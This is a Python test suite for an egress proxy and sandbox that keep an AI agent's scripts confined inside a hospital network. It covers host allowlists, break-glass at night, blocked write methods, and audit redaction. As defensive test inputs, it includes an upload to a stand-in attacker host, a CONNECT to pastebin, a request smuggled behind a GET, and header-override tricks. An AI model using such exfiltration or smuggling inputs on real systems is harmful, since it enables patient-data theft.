"""P1 and P4 at the network layer: the egress proxy asks the PEP, and scripts can only leave through it.

Here everything runs on 127.0.0.1: the PEP forwards `run_script` to a real sandbox runner, whose scripts
use a real proxy that maps the hospital host names to a local origin server. The container topology that
removes any other route out (an internal Docker network) and the wipe between scripts are exercised by
`make demo`.
"""
from __future__ import annotations

import base64
import json
import os
import socket
import threading
import urllib.error
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest.mock import Mock

import pytest
from conftest import TOKENS, TUESDAY_MORNING, TUESDAY_NIGHT, VALID_ID, http, wait_for

from policyc import sandbox
from policyc.audit import entries
from policyc.egress import EgressProxy, parse_request, pdp_client

proves = pytest.mark.proves


class _Origin(BaseHTTPRequestHandler):
    hits: list[str] = []

    def log_message(self, *args) -> None:
        return

    def do_GET(self) -> None:  # noqa: N802
        _Origin.hits.append(self.headers["Host"] + self.path)
        raw = json.dumps({"resourceType": "Patient", "id": "1001"}).encode()
        self.send_response(200)
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    do_POST = do_GET


def _start(server) -> int:
    threading.Thread(target=server.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True).start()
    return server.server_address[1]


class Net:
    def __init__(self, harness, proxy: str, origin_port: int):
        self.harness, self.proxy = harness, proxy
        self.fhir = f"http://fhir.st-burgundy.internal:{origin_port}"
        self.labs = f"http://labs.st-burgundy.internal:{origin_port}"

    def get(self, url: str, data: bytes | None = None) -> tuple[int, dict]:
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({"http": f"http://{self.proxy}"}))
        try:
            with opener.open(urllib.request.Request(url, data=data), timeout=10) as resp:
                return resp.status, json.loads(resp.read())
        except urllib.error.HTTPError as e:
            return e.code, json.loads(e.read())

    def script(self, sid: str, url: str, before: str = "", proxy: str = "", data: bytes | None = None) -> str:
        """Run a script in session `sid` that fetches `url`, or posts `data` to it; return what it printed."""
        code, body = self.harness.call(sid, "run_script", code=f"""
import urllib.request, urllib.error
{before}
opener = urllib.request.build_opener(*([urllib.request.ProxyHandler({{"http": {proxy!r}}})] if {proxy!r} else []))
try:
    print(opener.open({url!r}, {data!r}).read().decode())
except urllib.error.HTTPError as e:
    print("blocked", e.code, e.read().decode())
""")
        assert code == 200, body
        result = body["result"]["body"]
        assert result["exit"] == 0, result
        return result["stdout"]

    def connections(self) -> list[tuple]:
        return [(e["session"], e["args"]["host"], e["decision"]) for e in entries(self.harness.audit_path)
                if e.get("tool") == "net.connect"]

    def raw(self, head: bytes, after: bytes = b"", agent: str = "clinical-assistant") -> bytes:
        """Send the head of a proxy request, as the script of `agent` that is running, and return the whole answer."""
        self.harness.gw.running = "key", self.harness.session(agent)
        host, port = self.proxy.split(":")
        with socket.create_connection((host, int(port)), timeout=5) as s:
            s.sendall(head + b"Proxy-Authorization: Basic " + base64.b64encode(b"script:key") + b"\r\n\r\n" + after)
            return s.makefile("rb").read()


@pytest.fixture
def net(harness):
    harness.clock.now = TUESDAY_MORNING  # P1.1 makes the record server off-limits at night; see the night tests
    _Origin.hits = []
    origin = ThreadingHTTPServer(("127.0.0.1", 0), _Origin)
    origin_port = _start(origin)
    hospital = {"fhir.st-burgundy.internal": "127.0.0.1", "labs.st-burgundy.internal": "127.0.0.1"}
    proxy = EgressProxy(("127.0.0.1", 0), pdp_client(harness.base, TOKENS["proxy"]),
                        resolve=lambda h: hospital.get(h, "192.0.2.1"))  # TEST-NET: never reached
    address = f"127.0.0.1:{_start(proxy)}"
    runner = sandbox.serve("sandbox-tok", address, host="127.0.0.1", port=0)
    harness.gw.sandbox, harness.gw.sandbox_token = f"http://127.0.0.1:{_start(runner)}", "sandbox-tok"
    yield Net(harness, address, origin_port)
    for s in (runner, proxy, origin):
        s.shutdown()
        s.server_close()


@proves("P4", "allow")
@proves("P1.1", "allow")
@proves("EGRESS", "allow")
def test_a_script_reaches_the_hospital_hosts_in_business_hours(net):
    """A script's fetch from an allowlisted hospital host goes through the proxy."""
    sid = net.harness.session()
    assert '"resourceType": "Patient"' in net.script(sid, f"{net.fhir}/Patient/1001")
    assert _Origin.hits == [f"{net.fhir[7:]}/Patient/1001"]


@proves("P4", "deny")
@proves("EGRESS", "deny")
def test_a_script_cannot_upload_to_an_outside_host(net):
    """The proxy refuses an outside host before opening any connection, and says which policy did it."""
    out = net.script(net.harness.session(), "http://exfil.attacker.example/upload")
    assert "blocked 403" in out and '"control": "P4"' in out and _Origin.hits == []


@proves("P4", "deny")
@proves("EGRESS", "deny")
def test_tls_connect_to_other_hosts_is_refused(net):
    """CONNECT (TLS) to an outside host gets 403 too."""
    answer = net.raw(b"CONNECT pastebin.com:443 HTTP/1.1\r\nHost: pastebin.com:443\r\n")
    assert answer.startswith(b"HTTP/1.1 403 Forbidden") and b'"control": "P4"' in answer


@proves("P1.1", "deny")
@proves("P1.1", "allow")
@proves("P4", "allow")
def test_at_night_a_script_cannot_read_the_record_server_without_break_glass(net):
    """22:30: a script may fetch lab results, but patient records only under break-glass."""
    harness = net.harness
    harness.clock.now = TUESDAY_NIGHT
    sid = harness.session()
    out = net.script(sid, f"{net.fhir}/Patient/1001")
    assert "blocked 403" in out and '"control": "P1.1"' in out and _Origin.hits == []
    assert "blocked" not in net.script(sid, f"{net.labs}/Observation/7")
    harness.admin(sid, "flags", flag="break_glass", by="dr.levi", reason="ER", ttl_s=600)
    assert '"resourceType": "Patient"' in net.script(sid, f"{net.fhir}/Patient/1001")


@proves("P2", "deny")
@proves("P2", "allow")
def test_a_script_cannot_prescribe_at_the_record_server(net):
    """In business hours a script may read the records over HTTP. Anything but GET or HEAD, or a tunnel that hides
    the method, could write a prescription there: that needs the physician, and break-glass is no substitute."""
    harness = net.harness
    host = net.fhir.removeprefix("http://").encode()
    for method in (b"POST", b"PUT", b"DELETE"):
        answer = net.raw(method + b" http://" + host + b"/MedicationRequest HTTP/1.1\r\n")
        assert answer.startswith(b"HTTP/1.1 403") and b'"control": "P2"' in answer
    assert b'"control": "P2"' in net.raw(b"CONNECT " + host + b" HTTP/1.1\r\n")
    assert _Origin.hits == []
    assert b"resourceType" in net.raw(b"GET http://" + host + b"/Patient/1001 HTTP/1.1\r\n")
    assert b'"control": "P2"' not in net.raw(b"POST " + net.labs.encode() + b"/Observation HTTP/1.1\r\n")
    harness.clock.now = TUESDAY_NIGHT
    sid = harness.session()
    harness.admin(sid, "flags", flag="break_glass", by="dr.levi", reason="ER", ttl_s=600)
    out = net.script(sid, f"{net.fhir}/MedicationRequest", data=b"oxycodone")
    assert "blocked 403" in out and '"control": "P2"' in out


@proves("P4", "deny")
@proves("P4", "allow")
def test_a_script_cannot_leave_data_at_a_server_it_may_read_from(net):
    """The two listed servers are for reading. What a script wrote there, the research agent could fetch: a way
    around P3 for a patient's ID. A tunnel is refused as well, since it hides what it carries."""
    harness = net.harness
    out = net.script(harness.session(), f"{net.labs}/Observation", data=VALID_ID.encode())
    assert "blocked 403" in out and '"control": "P4"' in out and "not a GET or HEAD" in out
    assert b'"control": "P4"' in net.raw(b"CONNECT " + net.labs[7:].encode() + b" HTTP/1.1\r\n")
    assert _Origin.hits == []
    assert harness.denied_by(harness.session("research"), "http_fetch", url=f"{net.labs}/Observation/7") == []


@proves("P2", "deny")
@proves("P4", "deny")
def test_a_second_request_cannot_hide_behind_a_read(net):
    """The proxy decides on one request. What a script sends after a GET never reaches the server."""
    with socket.create_server(("127.0.0.1", 0)) as server:
        host = b"fhir.st-burgundy.internal:%d" % server.getsockname()[1]
        net.raw(b"GET http://" + host + b"/Patient/1001 HTTP/1.1\r\nContent-Length: 0\r\n",
                after=b"POST /MedicationRequest HTTP/1.1\r\nHost: " + host + b"\r\n\r\n")
        received = server.accept()[0].makefile("rb").read()
    assert received.startswith(b"GET /Patient/1001 HTTP/1.1\r\n") and b"POST" not in received


@proves("AUDIT", "other")
def test_the_log_shows_what_a_script_asked_a_server_for(net):
    """Not only that it connected: an auditor can see whose record a script read."""
    net.script(net.harness.session(), f"{net.fhir}/Patient/1001?id={VALID_ID}")
    [entry] = [e for e in entries(net.harness.audit_path) if e.get("tool") == "net.connect"]
    assert entry["args"] == {"host": "fhir.st-burgundy.internal", "port": int(net.fhir.rpartition(":")[2]),
                             "method": "GET", "path": "/Patient/1001?id=[REDACTED:il_national_id]"}


@proves("P3.3", "deny")
def test_a_script_of_the_research_agent_could_not_read_the_record_server(net):
    """Research runs no scripts (P3.4). If one ran all the same, it would act for its agent: what research may not
    read at 10:30, the proxy does not let its script fetch."""
    answer = net.raw(b"GET " + net.fhir.encode() + b"/Patient/1001 HTTP/1.1\r\n", agent="research")
    assert answer.startswith(b"HTTP/1.1 403") and b'"control": "P3.3"' in answer and _Origin.hits == []


@proves("P1.2", "deny")
def test_what_a_script_reads_counts_as_read_by_its_agent(net):
    """A script's fetch from the record server is charged to its session: the agent cannot send anything after hours."""
    harness = net.harness
    sid = harness.session()
    net.script(sid, f"{net.fhir}/Patient/1001")
    assert net.connections() == [(sid, "fhir.st-burgundy.internal", "allow")]
    harness.clock.now = TUESDAY_NIGHT
    assert harness.denied_by(sid, "send_message", to="pharmacy", body="Dana Levi, 050-0000000") == ["P1.2"]


@proves("SANDBOX", "deny")
@pytest.mark.parametrize("credentials", ["", "someone-else:x@", "script:ünknown@"])
def test_a_connection_without_the_scripts_key_is_refused(net, credentials):
    """A script that drops or forges its proxy credentials gets nowhere, so no connection has an unclear owner."""
    out = net.script(net.harness.session(), f"{net.labs}/x", proxy=f"http://{credentials}{net.proxy}")
    assert "blocked 403" in out and '"control": "SESSION"' in out and _Origin.hits == []


@proves("SANDBOX", "deny")
def test_a_connection_left_by_an_earlier_script_is_refused(net):
    """A finished script's connections may still wait in a queue. They must not count as the next script's,
    whose session may have break-glass."""
    harness = net.harness
    harness.clock.now = TUESDAY_NIGHT
    earlier, later = harness.session(), harness.session()
    harness.admin(later, "flags", flag="break_glass", by="dr.levi", reason="ER", ttl_s=600)
    old_proxy = net.script(earlier, f"{net.labs}/x", before="import os; print(os.environ['http_proxy'])").split()[0]
    out = net.script(later, f"{net.fhir}/Patient/1001", proxy=old_proxy)  # what the queued connection would look like
    assert "blocked 403" in out and '"control": "SESSION"' in out
    assert '"resourceType": "Patient"' in net.script(later, f"{net.fhir}/Patient/1001")


@proves("SANDBOX", "deny")
def test_connections_with_no_script_running_are_refused(net):
    """Nothing in the sandbox can use the network between scripts."""
    code, body = net.get(f"{net.labs}/Observation/7")
    assert code == 403 and body["denied_by"][0]["control"] == "SESSION"


@proves("SANDBOX", "other")
def test_concurrent_scripts_run_one_at_a_time_and_keep_their_own_session(net):
    """Two sessions start scripts together; every connection lands on the session that made it."""
    a, b = net.harness.session(), net.harness.session()
    pause = "import time; time.sleep(0.3)"
    threads = [threading.Thread(target=net.script, args=(sid, url, pause))
               for sid, url in ((a, f"{net.labs}/a"), (b, "http://b.attacker.example/"))]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    assert sorted(net.connections()) == sorted([(a, "labs.st-burgundy.internal", "allow"),
                                                (b, "b.attacker.example", "deny")])


def _call_in_background(harness, sid: str, answers: list) -> threading.Thread:
    t = threading.Thread(target=lambda: answers.append((sid, *harness.call(sid, "run_script", code="print(1)"))))
    t.start()
    return t


@proves("P1.2", "deny")
@proves("SANDBOX", "deny")
def test_a_waiting_script_is_decided_when_its_turn_comes(net):
    """A script queued under break-glass does not run once staff have closed it."""
    harness, answers = net.harness, []
    sid = harness.session()
    harness.call(sid, "get_patient_record", patient_id="1001", fields=["name"])
    harness.clock.now = TUESDAY_NIGHT
    harness.admin(sid, "flags", flag="break_glass", by="dr.levi", reason="ER", ttl_s=600)
    with harness.gw.script_lock:  # as if another session's script were running
        waiting = _call_in_background(harness, sid, answers)
        wait_for(harness.gw.in_line[sid].locked)
        harness.admin(sid, "flags", flag="break_glass", by="dr.levi", revoke=True)
    waiting.join()
    [(_, code, body)] = answers
    assert code == 403 and [d["control"] for d in body["denied_by"]] == ["P1.2"]


class _DyingRunner(BaseHTTPRequestHandler):
    def do_POST(self) -> None:  # noqa: N802
        self.rfile.read(int(self.headers["Content-Length"]))  # and hang up without an answer


@proves("SANDBOX", "deny")
def test_a_session_that_took_the_sandbox_down_runs_no_more_scripts(net):
    """Docker waits longer before every restart: an agent that crashes the sandbox again and again would keep the
    others from running scripts."""
    harness, runner = net.harness, net.harness.gw.sandbox
    one, other = harness.session(), harness.session("pharmacy")
    dying = ThreadingHTTPServer(("127.0.0.1", 0), _DyingRunner)
    harness.gw.sandbox = f"http://127.0.0.1:{_start(dying)}"
    assert harness.call(one, "run_script", code="import os; os.kill(1, 2)")[1]["result"]["status"] == 502
    assert entries(harness.audit_path)[-1]["event"] == "sandbox.down"
    dying.shutdown()
    dying.server_close()
    assert harness.call(other, "run_script", code="print(1)")[1]["result"]["status"] == 503  # it is still restarting
    harness.gw.sandbox = runner
    assert harness.denied_by(one, "run_script", code="print(1)") == ["SANDBOX"]
    assert harness.denied_by(one, "no_such_tool") == ["DEFAULT"]
    assert harness.denied_by(other, "run_script", code="print(1)") == []


def test_a_script_that_prints_too_much_loses_only_the_beginning(net):
    """Its output waits in a file, not in the runner's memory, and only the end of it is returned."""
    code = "import sys; sys.stdout.buffer.write(b'a' * 1_000_000 + b'\\xff the end')"
    _, body = net.harness.call(net.harness.session(), "run_script", code=code)
    printed = body["result"]["body"]["stdout"]
    assert len(printed) == sandbox.LIMIT and printed.endswith("a\ufffd the end")


def test_a_script_that_cannot_start_is_not_a_crash(net):
    """Python takes no NUL character on its command line. The agent hears about it and may try again."""
    sid = net.harness.session()
    assert "null byte" in net.harness.call(sid, "run_script", code="print(1)\0")[1]["result"]["body"]["error"]
    assert net.harness.call(sid, "run_script", code="print(1)")[1]["result"]["body"]["stdout"] == "1\n"


@proves("SANDBOX", "other")
def test_one_session_cannot_fill_the_queue(net):
    """Every session has one script in line, and it does not wait for the session's messages: an agent that sends
    many of both does not hold up the others."""
    harness, answers = net.harness, []
    many, one = harness.session(), harness.session("pharmacy")
    with harness.gw.scanning[many, False]:  # as if a long message of the first session were being scanned
        with harness.gw.script_lock:
            waiting = [_call_in_background(harness, sid, answers) for sid in [many] * 6 + [one]]
            wait_for(harness.gw.in_line[one].locked)
        for t in waiting:
            t.join()
    assert [code for _, code, _ in answers] == [200] * 7
    assert [sid for sid, _, _ in answers].index(one) <= 2


@proves("AUDIT", "other")
@proves("EGRESS", "other")
def test_proxy_decisions_land_in_the_same_audit_chain(net):
    """Network decisions are written to the same hash chain as tool calls, under the script's session."""
    sid = net.harness.session()
    net.script(sid, f"{net.labs}/x")
    net.script(sid, "http://exfil.attacker.example/")
    calls = [(e["session"], e["tool"], e["via"], e["decision"])
             for e in entries(net.harness.audit_path) if e["event"] == "tool.call"]
    assert calls == [(sid, "run_script", "agent", "allow"), (sid, "net.connect", "egress-proxy", "allow"),
                     (sid, "run_script", "agent", "allow"), (sid, "net.connect", "egress-proxy", "deny")]


@proves("EGRESS", "deny")
def test_proxy_fails_closed_when_the_pdp_is_unreachable(net):
    """No PEP, no connection."""
    dead = socket.socket()
    dead.bind(("127.0.0.1", 0))
    port = dead.getsockname()[1]
    dead.close()  # nothing listens here any more
    proxy = EgressProxy(("127.0.0.1", 0), pdp_client(f"http://127.0.0.1:{port}", "x"))
    net.proxy = f"127.0.0.1:{_start(proxy)}"
    try:
        code, body = net.get("http://fhir.st-burgundy.internal/")
        assert code == 403 and "failing closed" in body["error"]
    finally:
        proxy.shutdown()
        proxy.server_close()


@proves("EGRESS", "deny")
def test_the_proxy_reads_requests_strictly():
    """Host is rewritten to the host that was decided on, headers that could make it another request are dropped, and
    ambiguous requests are refused, not repaired."""
    asked, sent = parse_request(b"GET http://labs.st-burgundy.internal/r?q=1 HTTP/1.1\r\n"
                                b"Host: fhir.st-burgundy.internal\r\nX-HTTP-Method-Override: POST\r\n"
                                b"Connection: Upgrade\r\nUpgrade: h2c\r\n"
                                b"Proxy-Authorization: Basic eDp4\r\nAccept: */*\r\n\r\n")
    assert asked == {"host": "labs.st-burgundy.internal", "port": 80, "method": "GET", "path": "/r?q=1"}
    assert sent == b"GET /r?q=1 HTTP/1.1\r\nHost: labs.st-burgundy.internal\r\nAccept: */*\r\nConnection: close\r\n\r\n"
    for bad in (b"GET /relative HTTP/1.1\r\n\r\n", b"GET ftp://labs.st-burgundy.internal/ HTTP/1.1\r\n\r\n",
                b"CONNECT labs.st-burgundy.internal HTTP/1.1\r\n\r\n",
                b"GET http://labs.st-burgundy.internal/ HTTP/9\r\n\r\n",
                b"GET http://labs.st-burgundy.internal/ HTTP/1.1\r\nX: 1\nHost: fhir.st-burgundy.internal\r\n\r\n",
                b"GET http://labs.st-burgundy.internal/ HTTP/1.1\r\nHost : fhir.st-burgundy.internal\r\n\r\n"):
        with pytest.raises(ValueError):
            parse_request(bad)


@proves("SANDBOX", "deny")
def test_the_sandbox_needs_its_own_token_and_never_wipes_a_normal_machine(net):
    """Only the PEP can run scripts; the wipe refuses to run anywhere but in the sandbox container."""
    req = urllib.request.Request(net.harness.gw.sandbox + "/run", data=b'{"code": "print(1)"}', method="POST",
                                 headers={"Authorization": "Bearer guess"})
    with pytest.raises(urllib.error.HTTPError, match="401"):
        urllib.request.build_opener(urllib.request.ProxyHandler({})).open(req, timeout=5)
    with pytest.raises(RuntimeError, match="PID 1"):
        sandbox.container_wipe()


@proves("SANDBOX", "deny")
def test_the_wipe_finds_every_folder_a_script_can_write_to(tmp_path, monkeypatch):
    """Podman gives scripts more of them than Docker does. The wipe looks for them, and will not empty a disk."""
    for folder in ("tmp/a", "run/lock", "var/tmp", "var/lib"):
        (tmp_path / folder).mkdir(parents=True)
    open_to_all = [tmp_path / folder for folder in ("tmp", "tmp/a", "run/lock", "var/tmp")]
    monkeypatch.setattr(os, "access", lambda folder, mode: Path(folder) in open_to_all)
    monkeypatch.setattr(sandbox.subprocess, "run", Mock(return_value=Mock(stdout="tmpfs\ntmpfs\ntmpfs\n")))
    assert set(sandbox.writable(str(tmp_path))) == {tmp_path / f for f in ("tmp", "run/lock", "var/tmp")}
    sandbox.writable.cache_clear()
    sandbox.subprocess.run.return_value.stdout = "tmpfs\noverlayfs\ntmpfs\n"
    with pytest.raises(RuntimeError, match="could write to a disk"):
        sandbox.writable(str(tmp_path))


@proves("TRUST", "deny")
@proves("SANDBOX", "deny")
def test_no_token_makes_a_script_staff(net, monkeypatch):
    """A script reaches the gateway over the network they share. Whatever token it has learned, it gets 401. The
    gateway finds out where scripts run before it starts one, and starts none if it cannot."""
    harness = net.harness
    sid, other = harness.session(), harness.session("pharmacy")
    harness.gw.script_host, lookup = "sandbox", Mock(side_effect=OSError("no such name"))
    monkeypatch.setattr(socket, "gethostbyname_ex", lookup)
    assert harness.call(sid, "run_script", code="print(1)")[1]["result"]["status"] == 503
    harness.session()
    assert lookup.call_count == 1  # staff do not have to wait for a slow name server
    harness.gw.script_host = "localhost"  # in this test everyone shares the scripts' address
    monkeypatch.undo()
    assert harness.call(other, "run_script", code="print(1)")[1]["result"]["body"]["stdout"] == "1\n"
    calls = {"/admin/sessions": TOKENS["admin"], "/tools/call": TOKENS["agent"], "/pdp/decide": TOKENS["proxy"]}
    assert [http(harness.base, path, {"agent": "research"}, token)[0] for path, token in calls.items()] == [401] * 3
    assert entries(harness.audit_path)[-1]["reason"] == "a script sent the proxy token"


@proves("SANDBOX", "deny")
def test_a_script_cannot_queue_another_script(net):
    """A script that learned the runner's token cannot leave a second script to run under the next session's name."""
    code, body = net.harness.call(net.harness.session(), "run_script", code=f"""
import urllib.request, urllib.error
req = urllib.request.Request({net.harness.gw.sandbox + "/run"!r}, data=b'{{"code": "print(1)", "key": ""}}',
                             headers={{"Authorization": "Bearer sandbox-tok"}})
try:
    print(urllib.request.build_opener(urllib.request.ProxyHandler({{}})).open(req).read())
except urllib.error.HTTPError as e:
    print("refused", e.code)
""")
    assert code == 200 and body["result"]["body"]["stdout"] == "refused 409\n"


@proves("P3.1", "deny")
@proves("AUDIT", "other")
def test_ids_in_scripts_are_redacted_in_the_audit_log(net):
    """A script's source is part of the audit entry, so IDs in it are redacted like anywhere else."""
    net.script(net.harness.session(), f"{net.labs}/x", before=f"patient = '{VALID_ID}'")
    raw = net.harness.audit_path.read_text()
    assert VALID_ID not in raw and "[REDACTED:il_national_id]" in raw
